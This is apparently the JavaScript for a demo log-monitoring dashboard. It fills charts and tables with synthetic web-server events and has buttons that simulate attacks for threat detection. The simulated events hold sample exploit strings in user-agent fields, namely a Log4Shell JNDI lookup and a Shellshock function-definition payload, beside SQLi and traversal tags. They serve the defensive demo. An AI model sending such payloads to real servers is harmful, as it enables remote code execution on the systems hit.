(function () {
  'use strict';
  const C = window.CrystalCore;
  const $ = id => document.getElementById(id);
  const CAPACITY = 250;
  const IPS = ['192.0.2.14', '192.0.2.28', '198.51.100.7', '198.51.100.42', '203.0.113.9', '203.0.113.55', '2001:db8::10', '2001:db8::42'];
  const PATHS = ['/', '/pricing', '/docs/getting-started', '/api/v1/status', '/api/v1/items?page=[redacted]', '/assets/app.css', '/blog/nginx-observability', '/api/v1/search?q=[redacted]'];
  const AGENTS = [
    'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 Chrome/131.0.0.0 Safari/537.36',
    'Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 Version/18.1 Mobile Safari/604.1',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_7) AppleWebKit/605.1.15 Safari/605.1.15',
    'Googlebot/2.1 (+http://www.google.com/bot.html)',
    'Mozilla/5.0 compatible; Claude-SearchBot/1.0',
    'curl/8.5.0'
  ];

  const events = [];
  const history = Array(40).fill(0);
  let rps = 0;
  let paused = false;
  let chip = '';
  let query = '';

  function node(tag, text, className) {
    const el = document.createElement(tag);
    if (text !== undefined) el.textContent = String(text);
    if (className) el.className = className;
    return el;
  }
  function pick(list) { return list[Math.floor(Math.random() * list.length)]; }
  function nowIso() { return new Date().toISOString(); }

  function randomEvent() {
    const roll = Math.random();
    const status = roll < 0.78 ? 200 : roll < 0.88 ? 304 : roll < 0.96 ? 404 : 502;
    const ua = pick(AGENTS);
    const isBot = /bot|curl/i.test(ua);
    return {
      time: nowIso(),
      ip: pick(IPS),
      method: Math.random() < 0.82 ? 'GET' : 'POST',
      path: pick(PATHS),
      status,
      bytes: 200 + Math.floor(Math.random() * 14000),
      is_bot: isBot,
      threat_score: 0,
      threat_tag: null,
      user_agent: ua
    };
  }

  const SCENARIOS = {
    sqli: () => ({ip: '198.51.100.77', method: 'GET', path: '/api/v1/search?q=[redacted]', status: 403, bytes: 312, is_bot: true, threat_score: 85, threat_tag: 'SQLi', user_agent: 'sqlmap/1.8'}),
    log4shell: () => ({ip: '203.0.113.99', method: 'GET', path: '/login', status: 400, bytes: 240, is_bot: true, threat_score: 95, threat_tag: 'Log4Shell', user_agent: 'Mozilla/5.0 ${jndi:ldap://example.invalid/a}'}),
    shellshock: () => ({ip: '192.0.2.88', method: 'GET', path: '/cgi-bin/status', status: 404, bytes: 196, is_bot: true, threat_score: 95, threat_tag: 'Shellshock', user_agent: '() { :; }; /bin/id'}),
    traversal: () => ({ip: '2001:db8::bad', method: 'GET', path: '/download?file=[redacted]', status: 400, bytes: 180, is_bot: true, threat_score: 90, threat_tag: 'Path Traversal', user_agent: 'nuclei/3.2.0'}),
    spike5xx: () => ({ip: pick(IPS), method: 'POST', path: '/api/v1/checkout', status: 503, bytes: 512, is_bot: false, threat_score: 0, threat_tag: null, user_agent: AGENTS[0]})
  };

  function pushEvent(ev) {
    events.unshift(ev);
    if (events.length > CAPACITY) events.length = CAPACITY;
    rps++;
  }

  Chart.defaults.color = '#9aa9c0';
  Chart.defaults.borderColor = 'rgba(255,255,255,.07)';
  Chart.defaults.font.family = 'system-ui, sans-serif';
  const trafficChart = new Chart($('demoTrafficChart'), {
    type: 'line',
    data: {labels: Array.from({length: 40}, (_, i) => (i - 39) + 's'), datasets: [{label: 'RPS', data: history, borderColor: '#38bdf8', backgroundColor: 'rgba(56,189,248,.12)', fill: true, tension: .3, pointRadius: 0, borderWidth: 2}]},
    options: {responsive: true, maintainAspectRatio: false, animation: false, plugins: {legend: {display: false}}, scales: {y: {beginAtZero: true, ticks: {precision: 0}}, x: {ticks: {maxTicksLimit: 6}, grid: {display: false}}}}
  });
  const statusChart = new Chart($('demoStatusChart'), {
    type: 'doughnut',
    data: {labels: ['2xx', '3xx', '4xx', '5xx'], datasets: [{data: [0, 0, 0, 0], backgroundColor: ['#34d399', '#818cf8', '#fbbf24', '#fb7185'], borderWidth: 0}]},
    options: {responsive: true, maintainAspectRatio: false, animation: false, cutout: '70%', plugins: {legend: {position: 'bottom', labels: {boxWidth: 10, padding: 14}}}}
  });
  window.addEventListener('resize', () => { trafficChart.resize(); statusChart.resize(); });

  function render() {
    const filtered = events.filter(ev => C.matches(ev, {query, chip}));
    const stats = C.summary(events);
    const inc = C.incidents(events);

    $('demo-total').textContent = stats.requests.toLocaleString();
    $('demo-err').textContent = (stats.requests ? (stats.errors * 100 / stats.requests) : 0).toFixed(1) + '%';
    $('demo-threats').textContent = stats.threats.toLocaleString();
    $('demo-incidents').textContent = inc.total.toLocaleString();
    $('demo-ips').textContent = stats.ips.size.toLocaleString();
    $('demo-match-count').textContent = filtered.length + ' / ' + events.length + ' shown';

    statusChart.data.datasets[0].data = stats.statuses;
    statusChart.update('none');

    const tbody = $('demo-tbody');
    tbody.replaceChildren();
    filtered.slice(0, 30).forEach(ev => {
      const tr = node('tr');
      const client = C.parseUserAgent(ev.user_agent);
      tr.append(node('td', new Date(ev.time).toLocaleTimeString([], {hour12: false}), 'demo-mono'));
      tr.append(node('td', ev.method, 'demo-mono'));
      const st = node('td');
      st.append(node('span', ev.status, 'demo-badge demo-s' + Math.floor(ev.status / 100)));
      tr.append(st);
      tr.append(node('td', ev.path, 'demo-mono'));
      tr.append(node('td', ev.ip, 'demo-mono'));
      tr.append(node('td', client.kind === 'Browser' ? client.browser + ' / ' + client.os : client.kind));
      const sig = node('td');
      sig.append(node('span', ev.threat_score ? ev.threat_tag : ev.is_bot ? 'BOT' : 'USER', 'demo-badge ' + (ev.threat_score ? 'demo-threat' : ev.is_bot ? 'demo-bot' : 'demo-user')));
      tr.append(sig);
      tbody.append(tr);
    });
    if (!filtered.length) {
      const tr = node('tr');
      const td = node('td', 'No synthetic events match the current filter.');
      td.colSpan = 7;
      tr.append(td);
      tbody.append(tr);
    }

    const incList = $('demo-incidents-list');
    incList.replaceChildren();
    inc.items.slice(0, 5).forEach(item => {
      const row = node('div', undefined, 'demo-rank-item');
      const top = node('div', undefined, 'demo-rank-row');
      top.append(node('strong', item.subject, 'demo-mono'), node('span', item.severity.toUpperCase(), 'demo-badge demo-threat'));
      row.append(top, node('span', item.kind + ' · ' + item.events.length + ' event(s) · ' + (item.tags.join(', ') || 'HTTP 5xx')));
      incList.append(row);
    });
    if (!inc.items.length) incList.append(node('p', 'Click a Simulate button above to trigger live incident correlation.'));

    const clientList = $('demo-clients-list');
    clientList.replaceChildren();
    const entries = [...stats.clientTypes.entries()].sort((a, b) => b[1] - a[1]).slice(0, 6);
    const maxVal = entries[0]?.[1] || 1;
    entries.forEach(([label, count]) => {
      const item = node('div', undefined, 'demo-rank-item');
      const row = node('div', undefined, 'demo-rank-row');
      row.append(node('span', label), node('span', count));
      const track = node('div', undefined, 'demo-rank-track');
      const fill = node('div', undefined, 'demo-rank-fill');
      fill.style.width = Math.round(count * 100 / maxVal) + '%';
      track.append(fill);
      item.append(row, track);
      clientList.append(item);
    });
  }

  for (let i = 0; i < 24; i++) pushEvent(randomEvent());
  for (let i = 0; i < history.length; i++) history[i] = 1 + Math.round(Math.abs(Math.sin(i * 0.45)) * 3);
  rps = 0;
  trafficChart.update('none');
  render();

  setInterval(() => {
    if (!paused) {
      const burst = 1 + Math.floor(Math.random() * 3);
      for (let i = 0; i < burst; i++) pushEvent(randomEvent());
    }
    $('demo-rps').textContent = paused ? '—' : rps;
    if (!paused) {
      history.shift();
      history.push(rps);
      trafficChart.update('none');
    }
    rps = 0;
    render();
  }, 1000);

  $('demo-toggle').addEventListener('click', () => {
    paused = !paused;
    $('demo-toggle').textContent = paused ? 'Resume simulation' : 'Pause simulation';
  });
  $('demo-clear').addEventListener('click', () => {
    events.length = 0;
    history.fill(0);
    trafficChart.update('none');
    render();
  });
  document.querySelectorAll('[data-sim]').forEach(btn => {
    btn.addEventListener('click', () => {
      const fn = SCENARIOS[btn.dataset.sim];
      if (!fn) return;
      const count = btn.dataset.sim === 'spike5xx' ? 6 : 2;
      for (let i = 0; i < count; i++) pushEvent({...fn(), time: nowIso()});
      render();
    });
  });
  $('demo-filter').addEventListener('input', e => { query = e.target.value; render(); });
  document.querySelectorAll('.demo-chip').forEach(btn => {
    btn.addEventListener('click', () => {
      chip = btn.dataset.chip;
      document.querySelectorAll('.demo-chip').forEach(other => other.classList.toggle('active', other === btn));
      render();
    });
  });
})();
